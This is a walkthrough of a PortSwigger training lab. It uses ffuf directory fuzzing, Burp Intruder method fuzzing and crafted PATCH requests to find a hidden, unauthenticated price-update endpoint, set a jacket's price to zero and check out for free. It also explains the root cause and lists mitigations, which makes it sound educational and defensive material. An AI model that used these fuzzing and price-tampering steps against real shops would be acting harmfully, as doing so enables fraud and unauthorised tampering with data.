# 📘 02 Lab: Finding and Exploiting an Unused API Endpoint

> **Lab URL:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/api-testing/lab-exploiting-unused-api-endpoint)
> **Category:** API testing
> **Difficulty:** 🟡 Practitioner
> **Status:** ✅ Solved

---

## 📋 Lab Description

This lab exposes a hidden, unused API endpoint for updating a product's price. The endpoint isn't linked anywhere in the application's UI and isn't documented, so it has to be discovered through fuzzing rather than reading. Once found, the endpoint turns out to accept an unauthenticated `PATCH` request that updates a product's price directly, without any of the validation the UI's checkout flow would normally enforce.

To solve the lab, discover the hidden endpoint, work out its expected request format through trial and error, use it to set the price of the leather jacket to `0`, then add it to the cart and successfully check out — buying it for free.

> **Scope:** This walkthrough is for the intentionally vulnerable PortSwigger training lab only. Do not test these techniques against systems you do not own or have explicit authorization to test.

---

## 🔍 Reconnaissance

### Step 1: Fuzz for hidden paths

Run `ffuf` against the application root with a standard wordlist, using an authenticated session cookie:

```bash
ffuf -u https://<lab-id>.web-security-academy.net/FUZZ \
     -w /usr/share/wordlists/dirb/common.txt \
     -b "session=<session-cookie>" \
     -mc 200,301,302 -t 100
```

This surfaces several in-scope paths (`cart`, `filter`, `login`, `logout`, `my-account`, etc.), confirming the app has more reachable surface than the nav bar shows.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_31_26" src="https://github.com/user-attachments/assets/80197332-8ba8-4616-9ca6-0f1e3f443cb6" />



### Step 2: Discover the hidden `/api/products/{id}/price` endpoint

Browsing a product page and probing around it (or fuzzing API-style paths) reveals an endpoint not referenced anywhere in the rendered HTML:

```
/api/products/1/price
```

### Step 3: Fuzz allowed HTTP methods

Send the request to Burp Intruder and fuzz the HTTP verb itself (`GET`, `PATCH`, `ADD`, `HEAD`, `PUT`, `DELETE`, `OPTIONS`, `POST`):

```
§GET§ /api/products/1/price HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
```

Results show `GET` returns `200`, `PATCH` returns `400` (meaning it's accepted but the request is malformed), and everything else returns `404`/`405`:

| Payload | Status | Meaning |
|---|---|---|
| `GET` | 200 | Allowed |
| `PATCH` | 400 | Allowed, but request was malformed |
| *(empty)* | 404 | Not found |
| `ADD`, `HEAD`, `PUT`, `DELETE`, `OPTIONS`, `POST` | 405 | Not allowed |

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_13_42" src="https://github.com/user-attachments/assets/57662057-b7b7-47e0-8d2c-7acea4ed8839" />

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_13_52" src="https://github.com/user-attachments/assets/4b0b00f4-c5b1-43a2-8eea-d37afe040c36" />


### Step 4: Confirm with OPTIONS

Sending an explicit `OPTIONS` request confirms exactly which methods the endpoint supports:

```
HTTP/2 405 Method Not Allowed
Allow: GET, PATCH
```

This confirms `PATCH /api/products/1/price` is a real, functioning write endpoint that the UI never calls.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_14_32" src="https://github.com/user-attachments/assets/9313c17f-c942-4728-a076-43239d2d8c2b" />


---

## 🚀 Exploitation

### Step 5: Work out the expected content type

Send a bare `PATCH` request with no body:

```
PATCH /api/products/1/price HTTP/2
```

Response:
```json
{"type":"ClientError","code":400,"error":"Only 'application/json' Content-Type is supported"}
```

Add the missing header:
```
Content-Type: application/json
```

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_15_25" src="https://github.com/user-attachments/assets/1f8adb95-19fd-471d-850b-cd5cb59e5176" />


Sending the header alone with no body produces a `500 Internal Server Error`, confirming the server now expects a JSON body to parse.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_15_48" src="https://github.com/user-attachments/assets/74cbd95b-e691-4236-a95c-a42a299d13a3" />


### Step 6: Work out the expected JSON shape

Try an initial guess at the payload shape, including an extra decoy field:
```json
{
  "price": "$1337.00",
  "message": "🔥 Don't delay, purchase yours today! 1 people have this item in their baskets right now! 🔥"
}
```

Response:
```json
{"type":"ClientError","code":400,"error":"'price' parameter must be a valid non-negative integer"}
```

This reveals two things: the `message` field is accepted/ignored without complaint, and — more importantly — `price` must be an **integer**, not a formatted currency string.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_17_00" src="https://github.com/user-attachments/assets/163a599d-d86e-4071-9283-14f4a80db28a" />

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_17_13" src="https://github.com/user-attachments/assets/c518c172-d7fa-4399-9ba4-7299124ddda6" />


### Step 7: Determine the price's unit (cents vs. dollars)

Send:
```json
{"price": 1337}
```

Response:
```json
{"price":"$13.37"}
```

This confirms the integer is interpreted as **cents**, and the server's response conveniently echoes the resulting formatted price back.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_18_34" src="https://github.com/user-attachments/assets/d3292e1b-a0e1-4c36-afd4-1e8d7538aafd" />


Confirm the pattern by sending `1`:
```json
{"price": 1}
```
Response: `{"price":"$0.01"}`

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_18_45" src="https://github.com/user-attachments/assets/515f51b4-3d0d-423a-b54a-f2239c3b081e" />


### Step 8: Zero out the price

Send:
```json
{"price": 0}
```
Response: `{"price":"$0.00"}` — the product's price is now free.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_18_55" src="https://github.com/user-attachments/assets/606520e9-9e9e-4df2-ab37-4717e0b43c24" />


### Step 9: Add the item to the cart and check out

Back in the browser, add the (now free) "Lightweight 'l33t' Leather Jacket" to the cart. The cart correctly reflects the manipulated price:

```
Price: $0.00   Quantity: 1   Total: $0.00
```

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_20_26" src="https://github.com/user-attachments/assets/96ff0e2c-8c2b-4ea4-8837-d3f93d9ba2ab" />


Click **Place order**. The order confirms successfully at `$0.00`, and the lab flips to **Solved**.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_04_20_44" src="https://github.com/user-attachments/assets/932d9a89-1d48-4fb4-99ee-7fb9da8077cb" />


---

## 🔄 Attack Flow Summary

| Step | Action | Expected result |
|---|---|---|
| 1 | Fuzz the application root with `ffuf` | Reveals additional reachable paths beyond the visible UI |
| 2–4 | Discover `/api/products/1/price`, fuzz HTTP methods, confirm with `OPTIONS` | `Allow: GET, PATCH` — an unused write endpoint exists |
| 5 | Send `PATCH` with no body / headers | Reveals required `Content-Type: application/json` |
| 6 | Send a guessed JSON body | Reveals `price` must be a non-negative **integer**, not a formatted string |
| 7 | Send `{"price": 1337}` / `{"price": 1}` | Reveals the integer represents **cents** |
| 8 | Send `{"price": 0}` | Product price set to `$0.00` |
| 9 | Add item to cart and check out | Order placed for `$0.00`; lab marked as solved |

---

## 🧠 Key Takeaways

### 1. Root cause

A fully functional, unauthenticated price-update endpoint was shipped to production without ever being wired up to (or protected the way) the UI's own checkout logic. Because nothing in the application referenced it, it received no access control and no business-logic validation — "unused by the front end" was mistaken for "unreachable."

### 2. Impact

Any unauthenticated user who discovers this endpoint through fuzzing can rewrite the price of any product in the catalog to whatever they like — including zero — completely bypassing the store's actual pricing logic and defeating any payment/checkout validation that depends on trusting the displayed price.

### 3. Mitigation strategies

| Defense | Recommendation |
|---|---|
| **Remove dead/unused endpoints** | If no client calls an endpoint, don't ship it. Dead code with write access is still an open door. |
| **Authenticate and authorize every mutating endpoint** | A `PATCH`/`PUT`/`DELETE` endpoint should always require appropriate authentication and role checks, regardless of whether the UI calls it. |
| **Never trust client-supplied prices** | Prices used in checkout/payment calculations should be re-derived server-side from a trusted source (the product catalog/database), never taken from a value previously written by any client-reachable endpoint. |
| **Validate input strictly and by type** | Don't silently accept or reinterpret malformed input (e.g. implicitly converting currency strings) — reject anything that doesn't match the exact expected schema. |
| **Fuzz your own API surface before attackers do** | Regularly run directory/method fuzzing against your own staging environments to catch endpoints that were never meant to be exposed. |

---

## 📚 References

- [PortSwigger — API testing](https://portswigger.net/web-security/api-testing)
- [PortSwigger — Finding and exploiting an unused API endpoint (lab)](https://portswigger.net/web-security/api-testing/lab-exploiting-unused-api-endpoint)
- [OWASP API Security Top 10](https://owasp.org/www-project-api-security/)

---

## 📸 Screenshots

All screenshots:

1. `01-ffuf-directory-fuzzing.png` — directory fuzzing with `ffuf` revealing reachable paths
2. `02-intruder-method-fuzzing-patch.png` — Intruder HTTP-method fuzzing; `PATCH` returns `400`
3. `03-intruder-method-fuzzing-put.png` — Intruder results; disallowed methods return `405`
4. `04-options-request-allow-header.png` — `OPTIONS` request confirming `Allow: GET, PATCH`
5. `05-missing-content-type-header.png` — discovering the required `Content-Type: application/json`
6. `06-missing-json-body-500-error.png` — `500 Internal Server Error` with header but no body
7. `07-price-must-be-integer-error.png` — error revealing `price` must be a non-negative integer
8. `08-removing-message-field.png` — trimmed payload, still refining the price format
9. `09-price-1337-cents-response.png` — `{"price":1337}` → `$13.37`, confirming price is in cents
10. `10-price-1-cent-response.png` — `{"price":1}` → `$0.01`
11. `11-price-0-response.png` — `{"price":0}` → `$0.00`
12. `12-cart-zero-price-item.png` — cart showing the item at `$0.00`
13. `13-order-confirmed-lab-solved.png` — order confirmation page, lab marked as solved

> 📝 **Author:** Saber Hasan Swoyon
> 📅 **Date solved:** 2026-12-19
